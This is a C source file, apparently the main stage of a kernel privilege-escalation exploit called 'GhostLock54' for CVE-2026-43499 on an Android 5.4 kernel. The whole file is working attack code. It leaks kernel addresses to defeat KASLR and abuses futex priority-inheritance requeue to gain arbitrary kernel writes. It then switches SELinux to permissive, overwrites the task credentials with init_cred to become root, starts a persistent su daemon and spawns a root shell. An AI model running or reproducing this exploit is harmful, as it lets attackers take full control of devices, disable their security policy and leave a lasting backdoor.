#include "common.h"

/* main.c -- first observable write: SELinux enforcing 1 -> 0
 *
 * Flow (per the 5.4.254 reference, re-derived for 5.4.86-ET):
 *   1. leak selinux_state via perf sampling of sel_read_enforce
 *   2. text = selinux_state - OFF_SELINUX_STATE (KASLR slide is uniform)
 *   3. Y: leak task_struct + syscall H, then lock pi2 and block on cond
 *   4. X: lock pi1, block on pi2 -> PI deadlock
 *   5. CMP_REQUEUE_PI must return -EDEADLK; SIGUSR1 kicks Y out of futex
 *   6. Y stamps the stale waiter through the rt_sigreturn FPSIMD copy
 *   7. sched_setscheduler(Y) walks the fake PI chain -> rb_erase write
 */

static void wait_or_die(atomic_int *v, long ms, const char *what) {
  if (!wait_atomic_ms(v, ms)) {
    pr_error("timeout: %s\n", what);
    _exit(3);
  }
}

static int g_daemonize;

static void keep_alive(void) {
  atomic_store(&g_park_y, 1);
  pr_info("keeping process alive to pin Y's kernel stack (reboot to clean)\n");
  signal(SIGINT, SIG_IGN);
  signal(SIGHUP, SIG_IGN);
  signal(SIGTERM, SIG_IGN);
  signal(SIGQUIT, SIG_IGN);
  for (;;) pause();
}

static void daemonize_and_exit(void) {
  fflush(stdout);
  pid_t p = fork();
  if (p < 0) keep_alive();
  if (p > 0) _exit(0);
  setsid();
  signal(SIGINT, SIG_IGN);
  signal(SIGHUP, SIG_IGN);
  signal(SIGTERM, SIG_IGN);
  signal(SIGQUIT, SIG_IGN);
  int fd = open("/dev/null", O_RDWR);
  if (fd >= 0) {
    dup2(fd, 0); dup2(fd, 1); dup2(fd, 2);
    if (fd > 2) close(fd);
  }
  for (;;) pause();
}

/* Once the task has init_cred (full caps, kernel domain), SELinux may be
 * switched off through the normal selinuxfs write instead of a second
 * (timing-sensitive) rb_erase chain. */
static int setenforce_user(int val) {
  int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  char c = (char)('0' + val);
  ssize_t n = write(fd, &c, 1);
  close(fd);
  if (n != 1) return -1;
  return read_enforce();
}

int main(int argc, char **argv) {
  int leak_only = (argc > 1 && strcmp(argv[1], "--leak-only") == 0);
  int root_check = (argc > 1 && strcmp(argv[1], "--root-check") == 0);
  int root_mode = (argc > 1 &&
                   (!strcmp(argv[1], "--root") || !strcmp(argv[1], "-s") ||
                    root_check));
  int skip_enforce = 0;
  for (int i = 1; i < argc; i++) {
    if (!strcmp(argv[i], "--no-enforce")) skip_enforce = 1;
    if (!strcmp(argv[i], "--daemonize")) g_daemonize = 1;
  }
  g_leak_only = leak_only;
  setvbuf(stdout, NULL, _IONBF, 0);
  g_pid = getpid();
  timer_reset();

  if (argc > 1 && !strcmp(argv[1], "--daemon"))
    return su_daemon();
  if (argc > 1 && !strcmp(argv[1], "--su"))
    return su_client(argc - 2, argv + 2);
  if (argc > 1 && !strcmp(argv[1], "--ctl"))
    return ctl_main(argc - 2, argv + 2);

  pr_info("GhostLock54 ET8155 -- CVE-2026-43499 first-write stage\n");
  pr_info("pid=%d uid=%d gid=%d%s%s%s\n", (int)g_pid, getuid(), getgid(),
          leak_only ? " (leak-only)" : "",
          root_check ? " (root-check)" : (root_mode ? " (root stage)" : ""),
          skip_enforce ? " no-enforce" : "");
  log_context("pre-exploit");
  log_self_status();

  if (getuid() != 0 && getuid() != 2000) {
    pr_error("run as adb shell (uid 2000) or root\n");
    return 1;
  }

  if (argc > 1 && strcmp(argv[1], "--selftest") == 0)
    return selftest_perf_parser() == 0 ? 0 : 1;

  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = sigusr1;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = 0; /* no SA_RESTART: SIGUSR1 must interrupt WAIT_REQUEUE_PI */
  if (sigaction(SIGUSR1, &sa, NULL) != 0) {
    pr_error("sigaction(SIGUSR1) failed: %s\n", strerror(errno));
    return 1;
  }

  if (prepare_perf() != 0) return 1;

  g_selinux_state = leak_selinux_state();
  if (!g_selinux_state) return 1;
  g_text = g_selinux_state - OFF_SELINUX_STATE;
  if ((g_text & UINT64_C(0x1fffff)) != TEXT_LOW21 ||
      g_text < UINT64_C(0xffffff8000000000)) {
    pr_error("text base sanity check failed: 0x%016llx\n",
             (unsigned long long)g_text);
    return 1;
  }
  g_write_value = (g_text + OFF_LOG_BUF + UINT64_C(0xffff)) & ~UINT64_C(0xffff);
  if (((g_write_value >> 24) & 0xff) == 0)
    pr_warning("write_value byte3 == 0: selinux_state.initialized(+3) will be cleared\n");

  pr_info("text=0x%016llx slide=0x%016llx\n",
          (unsigned long long)g_text,
          (unsigned long long)(g_text - LINK_TEXT));
  pr_info("selinux_state=0x%016llx enforcing@+%llu\n",
          (unsigned long long)g_selinux_state,
          (unsigned long long)SELINUX_ENFORCING_OFF);
  pr_info("write_value=0x%016llx\n", (unsigned long long)g_write_value);

  uint64_t main_task = 0;
  if (root_mode) {
    main_task = leak_task_from_status("/proc/self/status");
    if (!main_task) {
      pr_error("main task leak failed\n");
      return 1;
    }
    pr_info("main task=0x%016llx init_cred=0x%016llx\n",
            (unsigned long long)main_task,
            (unsigned long long)(g_text + OFF_INIT_CRED));
  }

  pthread_t ty, tx;
  if (pthread_create(&ty, NULL, thread_y, NULL) != 0) {
    pr_error("pthread_create(Y) failed\n");
    return 1;
  }
  wait_or_die(&y_ready, 20000, "Y leak/task setup");
  if (atomic_load(&y_ready) < 0) {
    pr_error("Y leak failed\n");
    return 1;
  }

  if (leak_only) {
    pr_success("leak-only verification passed (no kernel write performed)\n");
    return 0;
  }

  wait_or_die(&y_locked_l2, 10000, "Y locks pi2");
  if (pthread_create(&tx, NULL, thread_x, NULL) != 0) {
    pr_error("pthread_create(X) failed\n");
    return 1;
  }
  wait_or_die(&x_locked_l1, 10000, "X locks pi1");
  wait_or_die(&y_parking, 10000, "Y parking");
  wait_or_die(&x_blocking, 10000, "X blocking");

  usleep(30000);

  pr_info("CMP_REQUEUE_PI(cond -> pi1)\n");
  long r = raw_futex(&cond, CMP_REQUEUE_PI_PRIVATE, 1, 0, &pi1, 0);
  cond = 1;
  __atomic_thread_fence(__ATOMIC_SEQ_CST);
  (void)syscall(SYS_tgkill, g_pid, g_tid_y, SIGUSR1);

  g_armed = 1;

  if (r != -EDEADLK)
    pr_warning("CMP_REQUEUE_PI returned %ld (expected %d)\n", r, -EDEADLK);

  if (!wait_atomic_ms(&y_done, 10000)) {
    pr_error("Y stamp timeout\n");
    keep_alive();
  }
  if (atomic_load(&y_done) < 0) {
    pr_error("Y stamp failed\n");
    keep_alive();
  }
  TIMER("deadlock detected, waiter armed");

  /* Reference flow: first stamp is (0,0) and a settle trigger arms the fake
   * lock; each write then resprays target/value and triggers again.  This is
   * the sequence that worked on the device for the first write. */
  if (trigger_pi() != 0)
    pr_warning("settle trigger sched_setscheduler failed\n");
  usleep(15000);
  TIMER("waiter settled");

  int first_ok = 0;
  if (root_mode && skip_enforce) {
    int cur = read_enforce();
    pr_info("--no-enforce: skip first write (enforce=%d)\n", cur);
    if (cur != 0) {
      pr_error("--no-enforce requires permissive; refusing cred/daemon\n");
      keep_alive();
    }
    first_ok = 1;
  } else {
    int before = read_enforce();
    pr_info("enforce before = %d\n", before);
    pr_info("issuing rb_erase write: *(0x%016llx) = 0x%016llx\n",
            (unsigned long long)g_selinux_state,
            (unsigned long long)g_write_value);
    int wr = write_value(g_selinux_state, g_write_value);
    usleep(50000);
    int after = read_enforce();
    pr_info("enforce after  = %d (write_trigger=%d)\n", after, wr);
    if (after == 0) {
      first_ok = 1;
      pr_success("FIRST KERNEL WRITE OK: enforcing 1 -> 0 (getenforce => Permissive)\n");
    } else {
      pr_warning("first write not observed (before=%d after=%d)\n", before, after);
    }
  }

  if (root_mode && !first_ok) {
    pr_error("first write failed; refusing cred/daemon to avoid enforcing mixed state\n");
    keep_alive();
  }

  if (root_mode) {
    uint64_t init_cred = g_text + OFF_INIT_CRED;

    /* Copy the cred pointer (chain #2), then repair the init_cred uid/gid
     * that rb_erase's value dereference corrupts (chain #3).  Retry each
     * chain a few times because a respray stamp can miss. */
    int cred_ok = 0;
    for (int attempt = 1; attempt <= 3; attempt++) {
      int ok = write_value(main_task + TASK_CRED, init_cred);
      usleep(30000);
      if (ok && getuid() != 2000) {
        cred_ok = 1;
        pr_success("task->cred -> init_cred (attempt %d, uid=%d)\n",
                   attempt, getuid());
        break;
      }
      pr_warning("task->cred attempt %d not observed (uid=%d)\n",
                 attempt, getuid());
    }
    if (!cred_ok)
      pr_error("task->cred -> init_cred failed after retries\n");

    if (!write_value(main_task + TASK_REAL_CRED, init_cred))
      pr_error("task->real_cred -> init_cred failed\n");
    else
      pr_success("task->real_cred -> init_cred\n");

    int repair_ok = 0;
    for (int attempt = 1; attempt <= 3; attempt++) {
      int ok = write_value(init_cred + 0x04, 0);
      usleep(30000);
      if (ok && getuid() == 0) {
        repair_ok = 1;
        pr_success("init_cred uid/gid repaired to 0 (attempt %d)\n", attempt);
        break;
      }
      pr_warning("repair attempt %d not observed (uid=%d)\n",
                 attempt, getuid());
    }
    if (!repair_ok)
      pr_error("init_cred uid/gid repair failed after retries\n");
    usleep(50000);

    pr_success("[PARENT] uid=%d gid=%d euid=%d egid=%d\n",
               getuid(), getgid(), geteuid(), getegid());
    if (getuid() != 0) {
      pr_error("cred write not visible (uid=%d); expected 0\n", getuid());
      keep_alive();
    }
    pr_success("task->cred/real_cred -> init_cred OK\n");
    atomic_store(&g_park_y, 1);
    pr_info("Y parked; no further respray, CPU released\n");

    int e = read_enforce();
    pr_info("enforce before setenforce = %d\n", e);
    if (e != 0) {
      e = setenforce_user(0);
      pr_info("setenforce(0) via selinuxfs -> %d\n", e);
    }
    if (e == 0)
      pr_success("SELinux permissive (selinuxfs write, no second chain)\n");
    else
      pr_warning("setenforce failed (enforce=%d)\n", e);

    if (su_allow_default() == 0)
      pr_success("allowlist: uid 2000 (adb shell)\n");

    /* Managed-root daemon: listens for --su clients. */
    pid_t dpid = fork();
    if (dpid == 0) {
      setsid();
      return su_daemon();
    }
    if (dpid < 0) pr_warning("fork ghostlockd failed: %s\n", strerror(errno));
    else pr_success("ghostlockd started (pid %d)\n", (int)dpid);

    if (root_check) {
      log_self_status();
      pr_success("ROOT CHECK OK: uid=%d gid=%d (daemon up, no shell)\n",
                 getuid(), getgid());
      if (g_daemonize) daemonize_and_exit();
      keep_alive();
    }

    pid_t child_pid = fork();
    if (child_pid == 0) {
      pr_success("[CHILD] uid=%d gid=%d euid=%d egid=%d\n",
                 getuid(), getgid(), geteuid(), getegid());
      log_self_status();
      execl("/system/bin/sh", "sh", (char *)NULL);
      pr_warning("[CHILD] exec shell failed: %s\n", strerror(errno));
      _exit(1);
    }
    if (child_pid < 0) {
      pr_error("fork root shell failed: %s\n", strerror(errno));
      keep_alive();
    }
    int cstatus = 0;
    while (waitpid(child_pid, &cstatus, 0) < 0 && errno == EINTR) {}
    pr_info("root shell exited; keeping process alive to pin Y's kernel stack\n");
  }

  if (g_daemonize) daemonize_and_exit();
  keep_alive();
  return 0;
}






